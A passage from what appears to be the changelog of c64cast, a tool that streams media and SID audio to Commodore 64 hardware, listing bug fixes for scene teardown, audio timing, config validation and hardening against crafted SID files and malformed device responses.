  that was no longer running its program and the screen showed a text screen
  with no explanation. Now, when the audio stalls, c64cast looks once at the
  NMI vector and, on a hires or mhires scene, at the VIC's display mode. If
  either shows a crash it logs an error saying the C64 has crashed, ends the
  scene, and puts the machine back before the next scene starts. A run of
  one scene with `loop = false` stops there.

- **A capture block that arrived as a flat array crashed the mic callback.**
  All three capture paths spelled their mono fallback in a way that could only
  raise `IndexError` on the one input it existed for — inside a PortAudio
  callback, where the traceback goes to stderr rather than the log and audio
  simply stops. One shared downmix now, correct on both shapes. In the same
  callback, a link failure during a REU mic write is caught, counted and logged
  once per run instead of killing mic audio for the rest of the scene with
  nothing in the log to point at.

- **A chip-count change is refused, rather than half-applied, while a writer is
  still blocked on the link.** Bring-up and re-init both assign the ring's slot
  size; doing that under a live writer sent the rest of its blocked burst out at
  the new stride, so slots landed across slot boundaries and the C64-side player
  decoded the op stream shifted — storing attacker-supplied bytes at
  attacker-supplied addresses anywhere in memory. Both now leave the player down
  instead, and say so; the next scene activation brings it up.

- **A chip-count change mid-tune can no longer leave two writer threads racing
  one ring.** Re-initializing the player for a new SID count discarded its
  writer-thread handle after a bounded join, which is exactly the state the
  thread helper keeps a reference for: a writer still blocked in a DMA call was
  abandoned rather than waited for, and the restart then ran a second one
  against the same ring position counter. The handle is now kept, the loop exits
  on its own stop signal rather than a shared flag, and a start that would
  duplicate a live writer is refused and logged.

- **A CIA-timed SID tune could peg a core for the whole scene, and the guard
  against it was skipped on exactly those tunes.** The oscilloscope and the
  reactive-visuals feature stream size their poll period so one emulated PLAY
  pass fits inside a fraction of it — otherwise a multispeed tune's short
  period and long pass leave the thread running back to back, taking the render
  thread's time with it. The measurement came from the PLAY-rate probe, which
  read the tune's rate at the top of its loop and stopped as soon as it knew
  it. A tune that programs CIA #1 Timer A from its INIT settles the rate before
  the first pass, so the probe stopped having timed nothing, reported a pass
  cost of zero, and the floor never applied: a 399.3 Hz tune kept a 2.50 ms
  poll period against a pass it had never priced. The probe now times a pass
  before it reads the rate. A tune too expensive to probe at all is charged the
  worst a legal pass can cost rather than nothing — those were the same value
  before, and the cheap reading won.

- A CLI flag or an env var wrote past every load-time validator. All ten fired
  at parse time, one layer *below* the last layer that writes, so `--system
  nonsense` or a blank `--audio-device` reached the run unchecked and failed
  mid-show. `merge_cli` re-runs the battery on the final config.

- **A clip armed just before a MIDI Start launches on the next bar of the
  restarted grid.** A Start (or a Song Position Pointer) that moved the beat
  grid back under a pending launch left the clip waiting for the grid to climb
  back to the bar it was armed on, which could be minutes away.

- **A crafted `.sid` can no longer end the whole show with an emulator
  crash.** The host emulator's memory refused an address past `$FFFF` instead
  of wrapping the way a real 6510's address bus does, and six bytes of 6502
  were enough to ask for one. The resulting error was not the kind the SID
  pool pickers catch, so it unwound past "log it and try the next candidate"
  and aborted the playlist. Addresses wrap, and anything else the interpreter
  raises is now reported as a non-terminating pass — the same verdict a tune
  that spins gets.

- **A crafted `.sid` header could put a SID on the REU's own registers.** The
  U64 firmware force-aligns a split UltiSID core's base *downward*, so the
  address the multi-SID planner emits is not the one the header declared — and
  the guard that refuses a declared base over hardware c64cast drives itself
  never saw the emitted one. A PSID v4 header whose second and third SID bytes
  are `$F2` and `$F6` declares `$DF20` and `$DF60`, both spec-legal; the `1/4`
  split that covers them realized at `$DF00`, and that live REST PUT put a SID
  on the REU status/command/address/length registers the DAC audio pump and the
  ASID ring player both drive — the same ones the audio NMI handler reads
  `$DF03` back from mid-transfer. Two bytes of a downloaded tune chose it. The
  planner now tests every `$20`-granular instance a split level would realize
  and falls through to the next level, refusing outright (caller warns and uses
  the canonical layout) when no level fits. The reserved ranges are one tuple
  shared with the header decoder instead of a second copy, and they now also
  carry the **Ultimate Audio sampler's `$DF20-$DFFF`** — the page the FPGA
  plays video audio out of, which the same two paths could reach and which
  scene teardown's 25-byte zero write would have walked mid-playback. A tune
  declaring an extra SID anywhere in `$DFxx` therefore degrades to single-SID,
  as one declaring `$DF00` already did; `$DE00-$DEE0` is unaffected.

- **A Ctrl+C in the instant between startup finishing and the show
  beginning no longer leaves the machine held.** c64cast now releases it the
  same way it does at the end of a show.

- **A Ctrl+C that lands while a write to a slow machine is stuck part way no
  longer garbles the commands after it.** The steps that still run after it
  used to go out on the same connection, where the machine read them as the
  rest of the cut write. On an Ultimate the connection is now dropped and
  reopened; on a TeensyROM+ the next command first waits about a second and a
  half for the cartridge to give up on the cut one.

- **Every scene change now gives the C64 keyboard back after a failed teardown.** When a bitmap scene's or a `big_text` overlay's teardown lost the writes that unhook its raster IRQ, only the next "UP NEXT" card, or a scene that hooks an IRQ of its own, re-armed CIA #1. A jump that skips the card, a launched clip, a broadcast, a reload, a one-scene loop or a pause left pause, skip and the other C64-keyboard controls dead until then. Each of them now releases the leaked handler first.

- **A DAC calibration measured on an ARMSID now plays in the model it was
  measured in.** The calibration records the chip's model (`"ARMSID 6581"`)
  and a run that plays through the table switches the chip to that model,
  putting yours back at the end; before, a table measured in one model played
  through the other model's ladder.

- **A DAC calibration now puts an ARMSID back into the model it was
  calibrated in when the calibration ran without socket detection** (on
  a TeensyROM+, or when detection failed). The table used to play in whatever
  model the chip happened to be in. The chip at `$D400` is now switched for the
  run and put back afterward, on any link.

- **A dead audio worker was invisible, and could come back as a second one.**
  `stop()` joins the worker with a one-second bound, because a ring write on a
  stalled link can outlast it — but it neither said so nor stopped the next
  scene from starting a second worker into the same ring. A survivor is now
  reported, and each worker is fenced to the start that created it, so it exits
  on its own instead of being resurrected by the next scene's start. Worker
  liveness also joins `AudioStreamer.stats()`, which is what the crash
  handler's flag was always for.

- **A decimal number in `[color].force_palette_colors` is now a config
  error.** An entry like `6.5` crashed the run with a Python traceback instead
  of the usual message naming the field.

- **A deeply nested JSON answer no longer crashes the connect.** Anything
  answering at the Ultimate's address with a JSON body nested some 60,000
  levels deep (60 KB of `[`) made Python's decoder run out of stack, and the
  error that raised slipped past the handlers meant for a bad answer: the
  device-identity line and the config-category probe at connect, and the
  keyboard and joystick input reads, raised into the run instead of treating
  the answer as unreadable. They now handle it like
  any other body that isn't JSON. The diag tools' REST config read and write
  in `scripts/diags/` do too, and also no longer raise on a body that is JSON
  but not an object.

- **A directory of expensive SIDs no longer stalls scene startup unbounded.**
  Each candidate costs a host-emulated INIT plus a 50-pass PLAY pre-flight, and
  the tune prices both; with a per-candidate bound only, a pool of crafted
  tunes measured ~8.8 s of blocked startup before the scene gave up. Both pool
  walks — `waveform` and SID audio — now share one wall-clock analysis budget
  across the whole walk. A candidate refused because that budget ran out says
  so, instead of being reported as a tune that spins on a raster interrupt.

- **A `display = "random"` slideshow lost its dither and cell strategy on the
  first slide.** The runtime re-pick rebuilt its display mode from a second,
  hand-written copy of the factory's wiring, and that copy had drifted: it
  passed neither `dither_method` nor `cell_strategy`, so the documented
  static-scene resolution (`[color].dither = "auto"` → floyd-steinberg,
  `cell_strategy = "auto"` → error-min) was replaced by "no dithering" and
  frequency allocation from the very first image onward. The same copy handed
  two facts to the flicker resolver and withheld them from the double-buffer
  resolver in the same breath, so a slideshow running the REU mic pump could
  end up installing the `$0314` raster IRQ the pump already owns. There is one
  wiring object and one entry point now, shared by the factory and the scene.

- **A `display = "random"` slideshow's overlays were validated against one
  random pick.** `mcm` is in the pool and rejects a text overlay, so the same
  unchanged config loaded on roughly four runs in five and `--doctor` returned
  a different verdict from one invocation to the next — and when it did load,
  the runtime re-pick could still land on the rejected mode with no check at
  all. Every mode the pool can produce is checked now.

- **A dragged slider froze the effect rack and the tune panel for the rest of
  the session.** Both panels skip a rebuild while something inside them has
  focus (so a rebuild can't drag the handle out from under a finger), and a
  range keeps focus after a drag and a `<select>` after a change — so the first
  gesture stopped that panel updating until the performer happened to focus
  something else: a bypass flipped from a MIDI pad no longer showed, and after a
  scene advance the panel kept offering the previous scene's knobs. Both blur
  when the gesture ends, as the WLED page already did.

- **A DURATION set from the on-C64 menu now holds in a waveform scene.** The
  next tune picked from a folder of SIDs, or the next subtune SHIFT cycled
  to, used to take its song length (or the 180 s fallback) instead. The
  menu's value now holds for every tune and subtune, as a `duration_s` in
  the config does.

- **A failing step in a SID scene's teardown abandoned every restore after
  it.** `AsidScene`, `MidiScene` and `WaveformScene` each sequenced their whole
  teardown — the kernal IRQ vector and CIA #1 latch, silencing every mapped
  chip, the SID-address config restore, and the char-mode `$D018` — inside a
  single `try`. One transient DMA failure part-way through could therefore hand
  the next scene a machine still holding a sounding SID, a hooked IRQ, or a VIC
  left on the bitmap layout the scope had been using. Every guarantee is now
  its own guarded step: a step that fails is logged with its name and the
  remaining restores still run. `AsidScene` also closes its MIDI port before
  the restores rather than after them, so a reader thread abandoned by
  teardown's bounded join cannot read one more speed message and put CIA #1
  back on the stream's rate behind them. The four non-SID scenes with the same
  shape are guarded too: the `webcam` and generative scenes could hand the next
  scene a still-streaming audio pump or a leaked capture handle when the live
  `force_palette` worker failed to stop, the `video` scene could do both (plus
  suppress the next lap's first OSD repaint) when the record-border restore hit
  a link error, and the `launcher` scene could leave a `.crt` cartridge active
  when its input poller failed to join. The three composable audio sources are
  guarded on the same terms, and a failing step now says so: it is reported at
  ERROR with the name of the guarantee that was abandoned, where `AsidScene`
  and `MidiScene` previously logged at DEBUG — one line for the port close and
  one for the whole silence/restore group — and so said nothing at all unless
  you were running with `-v`. `WaveformScene` already reported at ERROR. A
  playlist run against an unreachable U64 is therefore noisier at every scene
  boundary than it was — one record per abandoned restore rather than none —
  which is the intended direction: those restores were being skipped silently
  before. The `sid` source wrapped the KERNAL-vector restore and the chip
  silences in one `try`, so a REST hiccup on the vector left every SID ringing
  until something else happened to write `$D418`. The `file` source could hand
  the next scene a streaming pump when its decode thread failed to start at all
  — on a machine out of threads, the audio output was already up and the failed
  thread was already recorded, so stopping the output was abandoned while
  trying to wait for a thread that had never run. It now records the thread
  only once it is running, so there is nothing to wait for when one cannot
  start. The `mic` and `listen` sources are guarded to match, though nothing
  reaches the raise their analyzer stop can give.

- **A file or folder with a comma in its name now plays.** `c64cast "Hello,
  World [id].mp4"` (yt-dlp names downloads after their titles) and the same
  path in a scene's `file` were cut at the comma and refused with a "doesn't
  match expected extension" error. A spec that as a whole names an existing
  file or directory is now that one path.

- **A flood of ASID messages can no longer leave the SID sounding or outlive
  teardown.** The reader drained its MIDI port until the queue was momentarily
  empty, which under a backlog never happens — so the register flush that
  follows the drain was never reached (the chip held whatever was last written
  and kept playing) and the stop check that ends teardown was never re-read.
  The drain is now bounded per pass and re-checks the stop signal inside it.

- **A system waiting for the ensemble audio slot sat out span broadcasts.**
  With three or more systems, a playlist whose next scene was waiting for a
  slot another system held ignored a conductor's broadcast, so its slice of a
  spanned big-text message stayed dark until the slot freed. It now plays its
  part of the broadcast and goes back to waiting afterwards.

- **A `generative` scene with `audio_source = "sid"` and no `file =` failed on
  a normal HVSC tree.** The recursive walk of the default SID directory was
  keyed to the *error-message label* `"waveform"`, and this arm passes a
  different label while sharing the same default directory — so it got a shallow
  listing, and every documented HVSC layout has zero `.sid` files at the top
  level. It was refused with "the default directory 'assets/sids' is missing or
  empty" on the exact tree a waveform scene plays out of the box. The recursion
  is an explicit keyword now, which also means rewording an error message can no
  longer switch HVSC discovery off.

- **A hostile or broken tune can no longer freeze playback indefinitely.** The
  host-side 6502 the oscilloscope runs in parallel bounded each INIT/PLAY call
  by *emulated cycles*, and py65 charges zero cycles for the 105 undocumented
  opcodes it does not implement — so a PLAY built out of those spun for free,
  measured at 7-21 seconds per frame against a budget meant to be 4 ms. Calls
  are now bounded by interpreter steps as well, an unimplemented opcode ends
  the pass with a warning instead of derailing the instruction stream, and the
  SHIFT-cycle's subtune search is capped the way scene setup's already was — a
  tune declaring 65535 subtunes used to walk all of them, one full emulation
  run each, on the render thread. A tune whose PLAY uses an undocumented
  opcode still plays: those are a normal idiom in hand-written players and the
  real 6510 runs them. What such a tune loses is the trust placed in the RAM
  footprint sampled from it, not its place in the playlist.

- **A launcher scene whose program fails to launch now gives way at once.** The
  scene used to sit on the freshly reset machine for its whole idle timeout
  (`duration_s`) before the playlist moved on.

- **A live mic on `[audio].use_reu_pump` keeps the host's share of its delay
  near 133 ms at 12 kHz (40–250 ms under mhires) instead of drifting.** Nothing tied the host's position in the REU mic ring to the
  pump that plays it. Under REU-staged `mhires` the delay grew by about
  1.8 seconds every ten seconds, until after about 34 s the host overwrote
  audio that had not played yet. Under `petscii` the pump caught up with
  the host after about 50 s and from then on played audio a lap (about 5 s)
  old. A host-side loop now reads the pump's position once a second and
  trims the input to hold the delay. A drift of up to 3 % is absorbed by
  resampling. A larger one, such as mhires's ~15 %, is absorbed by short
  crossfaded cuts that skip some input, so the pitch stays put. If the reads
  fail, the loop opens and the log says so (#560).

- **A live mic on `[audio].use_reu_pump` no longer drops out every couple of
  seconds after the machine speeds up mid-scene.** When the mic's delay had to
  be reset (the C64 caught up with the computer, or fell far behind), the
  correction that had been running before the reset carried on. If the C64 had
  meanwhile sped up, for instance as a bank-switched video mode got lighter,
  that stale correction caught it up again within seconds, and each reset is a
  short silence: in simulation, about 24 silences a minute. The correction now
  restarts from the speed the C64 is actually running at.

- **A live mic on `[audio].use_reu_pump` plays about 0.3 s behind the input
  at 12 kHz, down from about 0.73 s, and no longer replays old audio under
  mhires.** The 133 ms the host holds is only the first stage of the delay;
  the second is how far the C64 copies ahead of the sample it is playing,
  and nothing chose it. Without a bank-switched video mode the copying started
  behind the playback, so every sample waited most of an 8 KB lap. Under
  `mhires` it started just ahead, and playback could catch up with it and play
  audio from 0.7 s earlier. The scene now sets that lead to 2 KB (about
  170 ms) once both are running, and logs a warning if it cannot.

- **A live scene beside a `follower_only` sibling tore down every 30 seconds.**
  The single-scene duration default counted `[[scenes]]` entries, but
  follower-only scenes never reach the playlist and the playlist's own
  single-scene mode counts what it was handed. So the canonical ensemble shape —
  one webcam or blank scene plus a follower-only sibling — really was a
  single-scene playlist, yet the scene kept the finite 30 s default and
  re-opened the capture device every 30 seconds forever (and under `--no-loop`
  the show simply ended). It counts the rotation now.

- **A live stream no longer hangs a video scene's setup.** The audio peak scan
  read its input to the end before playback started, and a live stream (or
  any server that keeps sending) has none, so the scene never started and the
  playlist sat on the setup bar. A network stream that reports no length now
  stops the scan 10 seconds after it opens, and any network input stops it
  after 30 seconds without sound; the gain is set from what was read. A file
  that reports its length is still scanned to its end, however slowly it
  arrives.

- **A web-console live-tune value that is not a usable number is refused.** A
  `NaN`, `Infinity`, `true` or list value used to set the knob to the top of its
  range or do nothing while reporting success, and an integer too large for a
  float answered `POST /perf/command` with a 500. Each now answers
  `{"ok": false}` and leaves the knob where it was.

- **A lossy link that kept the REU audio pump's `$0314` from being restored no
  longer leaves the C64's clock and cursor running slow.** Until a later scene
  landed the restore, every timer interrupt still went to the pump's entry,
  which hands off to the KERNAL only every third tick. That entry is now
  replaced by a jump straight to the KERNAL.

- **A malformed controller profile no longer disables every clip pad.** When
  `[midi_control].controller_profile` named a profile file that failed to
  parse, the listener kept the base mapping as intended but also skipped
  folding in each `[[performance.clips]]` entry's own `pad`, so no clip
  launched from its pad for the rest of the run. Clip pads are now mapped
  whether or not the profile loads.

- **A MIDI controller could buy a traceback per message on the control
  surface.** `midi_control`'s reader, clock reader, and per-system action
  dispatch each logged a full traceback every time a message failed — which,
  for a held pad or a swept controller against a mapping this build mishandles,
  is once per message at the controller's rate, on the thread the next pad
  press waits behind. The same throttle the ASID wire got now bounds all three
  to one report per second per site: the first at ERROR with the traceback as
  before, repeats counted and folded into the next report. Nothing that used to
  reach the log at ERROR is lost — the first occurrence is always emitted.

- **A MIDI scene that follows a scene playing sound through the SID starts
  silent.** It turned the SID volume up before quieting the voices, so the
  tail of the previous scene's sound played as a brief stray note.

- A misspelled config *table* vanished without a diagnostic. Unknown *keys*
  were only ever found inside tables the loader applies, so `[hardwear]` or
  `[ultimate65]` produced nothing at all; a whole unrecognized table is now
  collected like a stray key, with a "did you mean" of its own, and `--doctor`
  renders it as a table rather than a key.

- **A multi-chip scope no longer discards `persistence` / `scroll_columns` in
  silence — and gives them back.** Per-window trails are not supported, so a
  stream or tune revealing a second SID forces every voice to the plain redraw
  path; that happened with nothing in the log and nothing in the docs, so a
  configured `persistence = "long"` simply stopped trailing mid-scene. It now
  warns, and the ASID example lists the limitation. The force was also one-way:
  a waveform scene that played a 2SID tune and then a 1SID one never got its
  trails back for the rest of the run. The render modes are re-derived on every
  reflow instead of being overwritten.

- **A multispeed tune could peg a CPU core for a whole scene.** The host
  emulator's catch-up batch is bounded by a fraction of one poll period, but a
  tune sets both the PLAY rate that period comes from (a CIA #1 Timer A latch,
  up to 8x the video rate) and the cost of a PLAY pass — and a pass runs before
  the clock is consulted, because truncating one would leave the oscilloscope
  showing half a frame's register writes. A 400 Hz latch against a 10 ms pass
  gave a 401% duty cycle, back to back, for the scene's whole duration. The
  poll thread's wakeup period is now floored against a measured pass cost so a
  pass fits inside its allowance, and a batch that blows its allowance on a
  single pass says so instead of looking complete. The scope (or the reactive
  visuals) then lags the audio, which is visible and logged once, rather than
  starving the render thread.

- **A network dropout on an Ultimate that spans a scene change no longer
  spoils the next scene.** A scene that started while the link was down used
  to play as if its setup had reached the machine: a video's audio stayed
  silent for the whole clip, a SID scene was skipped, and other setup state
  (the display mode's IRQ, the sampler's gate) never arrived. Now the scene
  waits, the log says the link is down, and once it answers the scene is
  set up again and plays from the start. In an ensemble, the other systems
  can take the audio while it waits.

- **A burst of clip-pad presses no longer starts a build thread per press.** Presses
  that arrive within one frame now start one build, at most four builds run at
  once while a slow clip (a URL that takes a while to resolve) is still loading,
  and the pad and look queues hold the newest 64 events while the show is
  paused instead of growing without limit and replaying all of them on resume.

- **A page URL mixed into a multi-entry `file =` spec was never resolved.**
  Only a whole-spec URL goes through yt-dlp, so such an entry stayed in the
  candidate pool as a raw page URL for PyAV to open as a media file — the exact
  cryptic `Invalid data found` failure the offline pre-check exists to prevent,
  and it happened even with the `yt` extra installed. It is refused at validate
  time with a message saying to give the URL a scene of its own.

- **A partly-sampled tune is now placed conservatively instead of optimistically.**
  Three places consult that trust flag; two of them logged a warning and then
  placed the player MC and the VIC display bank from the prefix anyway. The
  two whole-tune consumers (`waveform`, and a `generative` scene with
  `audio_source = "sid"`) no longer see the raw bitmap: on an untrusted sample
  both the player-avoid and display views widen to everything the tune was
  observed to touch, and the PLAY-time `$01` bank falls back to the address
  heuristic. A tune left with nothing free aborts its scene and the playlist
  advances, as it already did when no VIC bank was free. The SHIFT-cycle
  candidate walk now skips such a subtune the way it skips an unrenderable
  one, rather than repointing the display from a prefix mid-show — unless the
  display bank was pinned at startup, in which case nothing is being chosen
  from that sample and the subtune stays playable, cued only after any
  candidate whose own sample is whole.

- **A partly-torn-down system could be left holding hardware.** A failure part
  way through building one system's stack unwound by hand, in four different
  places, with no per-step guard — so a failing sampler restore stranded the
  API socket and the camera, and a failure anywhere after the REU provisioning
  step (an audio-streamer or preview construction failure) unwound nothing at
  all. Every resource is now registered on one ladder as it is acquired and
  released in reverse, each step guarded, whatever the failure.

- **A pause, or an A/B loop marked before any seek, in a video with a
  `start_s` keeps its place in the file.** The resume jumped back by
  `start_s`, and loop A was marked that far short, so the loop wrapped to the
  wrong place.

- **A performance clip's `color` override is now checked at load, the same as a
  scene's.** The `dither`, `motion_smoothing`, `color_match`, `cell_strategy`
  and `flicker_tolerance` checks read `[color]` and every `[[scenes]]` override
  but no `[[performance.clips]]` one, so a bad value in a clip was not caught
  at load. Such a config is now refused at load, naming the clip, and
  `--doctor` reports it.

- **A playlist or feed URL resolves only the entry it plays.** A video `file`
  URL (or a quick-playback argument) naming a playlist or an RSS feed played its
  first entry, but yt-dlp fetched every entry first, each with its own 20 s
  timeout and retries, while the C64 sat in reset; a long playlist or a slow
  site held the machine there for minutes. Only the first entry is fetched now.

- **A playlist reload could end the show over a pending scene jump.** A jump
  requested just before a reload (SIGHUP or the control plane) kept its index
  into the old scene list; when the reloaded list was shorter, the next scene
  change raised and the playlist stopped. A reload now drops the jump.

- **A `[playlist].videos_dir` entry that was a directory named `clips.mp4`
  became an interleaved video.** The interleave lister filtered on the extension
  alone with no regular-file check, unlike the identical listing a scene's
  `file =` gets, so the entry only failed once PyAV tried to open it. Both go
  through one lister now.

- **A populated directory whose name contains `[`, `*` or `?` was reported as a
  glob that matched nothing.** An existing *file* already won over glob
  interpretation — `Clip [videoid].mp4` is yt-dlp's own naming convention — but
  a directory did not, and the same convention produces such directories for
  playlist downloads. `os.path.isdir` is now tested before the glob branch, like
  `os.path.isfile` already was.

- **A preview run whose window had closed could not be stopped.** When
  `[preview]` is on, the main thread drives the window and joins the playlist
  threads itself when it stops — and that join had no timeout. Three ordinary
  paths reach it: the operator closes the window (documented as *not* a stop
  signal), a draw failure disables it, and, on the very first iteration, a
  headless opencv build or a machine with no display, where the window logs
  "preview disabled" and the show carries on. An untimed `join()` parks the
  main thread where no signal handler can run, and on the CLI the SIGINT and
  SIGTERM handlers are the *only* thing that sets the stop flag — so from that
  moment neither Ctrl+C nor a service manager's SIGTERM could end the run,
  teardown never happened, and the machine was left mid-session. It now uses
  the same polling join as the headless path, which is what the three other
  join sites were already changed to for exactly this reason. `[preview]` over
  SSH, and `[preview].enabled = true` on a headless install, are the runs that
  were affected.

- **A quiet ASID host no longer saturates the Ultimate DMA socket.** When the
  ring's write-ahead lead drains, the player pads "hold" slots so the SID keeps
  its last state. That padding had no pacing at all, so a spec-legal 16×
  multispeed stream that then went quiet padded at the link's maximum rate
  indefinitely — the entire measured write budget, spent on silence, with the
  render path queued behind it. Pads now go out in one batched write and cost a
  fixed handful of writes per second at any rate in the band.

- **A reactive scene playing an audio file through the 4-bit `$D418` DAC no
  longer misses some onsets.** The DAC's playback clock moved in steps of one
  ring chunk, about 85 ms at 12 kHz, so the analyzer's window jumped by its own
  length and a click near the edge of the only window that held it never
  flashed. The same clicks missed on every run. The clock now moves
  continuously between chunks, which also smooths video played over the DAC
  without the REU pump.

- **A `--calibrate-dac` re-run that fails its self-test no longer throws away
  the calibration you had.** The rejected measurement used to replace the
  socket's working table, so playback dropped to the linear curve; the old
  table now stays in use and the rejected run is saved beside it for
  diagnosis. A table for a chip that has since been swapped out is still
  dropped. A hand-edited table holding a value that is not a register byte
  is now refused rather than masked into a curve nobody measured.

- **A MIDI scene that comes round again in a looping playlist starts clean.**
  Notes held when it last ended, and the pitch bend in force then, carried
  into the next lap: the first note played came back bent, and releasing a new
  note could bring one of the old notes back on, sounding a key nobody held.

- **A gate clip whose pad was released no longer comes back.** Holding two gate
  pads and letting go of the first, then the second, brought the first clip back
  and left it playing with no pad held; the program both clips interrupted now
  returns instead.

- **A remote ASID frame no longer leaves the U64's SID address map rewritten
  for good.** The scene snapshots the SID-address config before it remaps, and
  restores it on teardown — but the snapshot is deliberately first-call-wins,
  and setup's mixer pass folded its own values into the same record first, so
  the remap's snapshot silently captured nothing. Any peer on the MIDI/network
  port could then send one `0x50`-`0x5F` register frame and permanently change
  the machine's SID addressing (`Auto Address Mirroring` included), with only
  pan and volume put back. The baseline is now taken at setup, before anything
  folds. The regression test that was supposed to cover this only passed
  because its fixture skipped `setup()`; it now drives the real lifecycle.

- **A remote video or audio URL whose server stops answering no longer
  freezes the show.** Opening a stream now gives up after 20 seconds, and a
  stream that goes silent mid-play gives up after 30 seconds without data, so
  the scene ends and the playlist moves on. Before, a server that accepted the
  connection and then sent nothing held the playlist on that scene forever.

- **A repeated ASID `0x31` no longer costs a hardware round trip each time.** An
  identical speed request is dropped instead of re-programming the CIA timer —
  each retune blocks on the single shared Ultimate DMA socket that the video
  render path also uses, and a host that sends `0x31` every frame was spending a
  large share of the write budget saying nothing new.

- **A REU-staged audio track longer than ~20 minutes overwrote the video
  staging region.** One byte is one sample, so the upload's footprint grows
  with the track's duration, and nothing at any layer bounded it: past
  `$E00000` at the 12032 Hz NTSC default it runs into the region the REU
  bank-swap bitmap path rewrites every frame, so the audio pump DMA'd bitmap
  bytes into the ring as full-scale garbage while the per-frame video writes
  shredded the audio — with no host-side error, on nothing more exotic than a
  long clip. The payload (and with it the EOF pad, which starts where the
  payload ends) is now bounded by the region and truncated with a warning.

- **A reused ASID scene no longer sends the previous tune's registers to the
  chip.** A flush writes the whole 25-byte register image, so the first frame of
  a new stream that touched a few registers carried the last tune's envelopes,
  pulse widths and filter settings along with it. Re-activation now clears the
  shadows with the rest of the stream state.

- **A run on an Ultimate whose `Vol Master` is OFF is no longer silent.**
  Firmware 3.15 adds a master level to the audio mixer (F2 → Audio Mixer on an
  Ultimate 64, Audio Output Settings on an Ultimate II+) and multiplies it into
  every source, so at OFF nothing is heard whatever the per-source rows say —
  while c64cast reported the sampler audible and set the SID levels as if it
  were. A run that wants audio now raises `Vol Master` from OFF to 0 dB, live
  and never saved to flash, and puts it back at teardown; any other level is
  left as you set it, and `sid_volume` levels are relative to it. `--doctor`
  reports the master level and names it when it is OFF, and DAC calibration
  measures at master unity. Firmware without the setting (3.14 and earlier,
  the C64 Ultimate's 1.1.0) behaves as before.

- **A run with no scenes configured opens the camera again.** With no config
  file and no media arguments, `python -m c64cast -u u64://HOST -d DEVICE` exited
  with "no scenes configured and no WebcamSource available" instead of showing
  the live camera, because the camera was never opened for the fallback scene.

- **A sampler scene that comes round again after the link to the Ultimate
  stalled mid-write no longer plays scrambled audio.** The stalled write could
  outlast the scene's stop, and the next play then ran a second writer beside
  it, so the two fed the same ring out of order. While the stalled write is
  still stuck, a video scene now plays that lap silent and an audio-file scene
  is skipped.

- **A scene could open on the tail of the previous scene's audio.**
  `AudioStreamer.stop()` drained its queue without bumping the splice epoch, so
  a producer that had captured its epoch before that drain — a file decoder
  still mid-encode, or one just released from the backpressure spin — landed a
  blob behind it. The next scene inherited it, and since the bring-up resets the
  pushed count but not the queued one, `position_seconds()` read 0 until it
  drained. `stop()` now bumps the epoch as soon as it clears `running`, the way
  `flush()` bumps ahead of its own drain, and `push_samples` is a no-op once
  stopped.

- **A scene hidden with the `osd.position` pad no longer stays dark for the
  rest of the run.** Performance mode is a per-scene flag re-stamped each lap,
  but the pad's hide was only ever stamped *on* — and the mode is turned back
  off from whichever scene is live then, which is never the scene it was
  hidden from. That scene kept a set flag nothing cleared, so on a looping
  playlist its OSD was dead for good and further taps on the pad did nothing.
  The re-stamp now writes the mode's actual value every lap, and a tap clears
  the run-level gate on the scene in front of it rather than inferring it, so
  the pad really does open whichever gate is shut.

- **A scene jump pressed while the "UP NEXT" card was up played the wrong
  scene.** A MIDI jump pad, a web-console jump or a WLED effect change landing
  during the card only ended the card early, so the scene it announced played
  instead, and the jump then fired on its own whenever that scene finished,
  minutes later. It now goes to the requested scene as soon as the card ends.

- **A scene now recovers when the C64 is reset or the Ultimate restarts
  under it** (the reset button, a reset from the Ultimate's menu or web
  remote, a power blip or a firmware crash). It used to keep running against
  a machine that had lost its picture setup, its audio setup and the REU and
  sampler settings c64cast had turned on, so the rest of the scene showed the
  BASIC screen. Now c64cast notices the reset within a moment, logs it, puts
  those settings back and starts the scene over. A restart while the link is
  still down at the end of a scene is caught before the next one starts. A
  program the launcher started owns the machine, so c64cast does not watch
  for a restart under it. A tune that clears the memory c64cast checks looks
  like a reset, so a second reset in one play of a scene is taken to be such
  a tune: c64cast logs a warning and stops checking until the next scene.

- A scene that falls back to its default media directory now logs the absolute
  directory it resolved to. The defaults are relative, so they resolve against
  the process's working directory — which for a daemon, a systemd unit or a
  container entrypoint is not necessarily where the operator thinks the media
  is.

- **A second config save destroyed the only copy of your hand-written show
  file.** Saving back live-tune changes copied the config to one fixed
  `<name>.bak` on *every* save, so the second save's backup was the first
  save's output — and `--overwrite` saves on every normal exit and Ctrl+C when
  anything was tuned, so two runs of a tuned show was all it took. The log line
  said "(backup .bak)" throughout, which read as reassurance. The `.bak` is now
  written once, only when it does not already exist, so it stays the file you
  authored however many times the show saves over itself; the log says which of
  the two happened. There is no undo for the previous save any more — the file
  worth keeping is the one nothing generated.

- **A second lap of an ASID scene no longer inherits the previous stream's
  cadence, chip count, or queued frames.** Playlists reuse scene instances, and
  setup hands the stored frame rate straight to the player — so lap 1's host
  chose the CIA rate lap 2 came up at, before a byte of the new stream arrived.
  The wire-owned state is reset on activation, including the PAL/NTSC standard a
  `0x31` may have switched (a hardware default restored for the wrong standard
  leaves the jiffy clock ~3.8% off).

- **A second lap of an ASID scene re-applies the SID address map.** Playlists
  reuse scene instances, and nothing reset the multi-SID state at teardown — so
  on lap 2 the growth check saw the chip count it had already reached, never
  re-issued the map the lap-1 teardown had just restored, and went on writing
  chips 2..N to addresses the machine no longer routed there.

- A second SIGINT/SIGTERM escalates to the default disposition per signal, as
  documented. One shared flag meant the first SIGTERM after a Ctrl+C took the
  escalation branch — arming the hard kill a signal earlier than promised, and
  dropping that SIGTERM's own stop request.

- A section's cascade behavior is now spelled out in exactly one place. The
  cascading list and a not-cascading list (each entry with its reason)
  together classify every scalar section plus `[color]` exactly once, and a
  test asserts the partition *and* that every section listed as cascading
  really does receive a master value — the check that would have caught the
  drift above. A master section that reaches nothing (today `[video]` alone)
  is now called out with a warning instead of being dropped in silence.

- **A seek, A/B loop wrap or resume in a video keeps the start of the sound
  it lands on.** The decoder can reach the new position and hand over its
  first sound before the old sound has been cleared out, and that sound was
  cleared out with it. The sound then started late, and after a seek into the
  last moment of a clip it did not play at all.

- **A seek or loop wrap could leave an ~85 ms stale-audio echo in the ring.**
  The audio worker holds one chunk in flight, and a transport splice that
  landed while it did dropped that chunk without writing anything into the ring
  span it had already been assigned — so the NMI replayed that span from one
  ring lap earlier, in the one place the splice design promises a
  constant-latency crosscut. The span is NEUTRAL-filled now, which also keeps
  the pacing servo's idea of the write head truthful across the splice. The
  pause path happened to cover this; a plain seek or loop wrap did not.

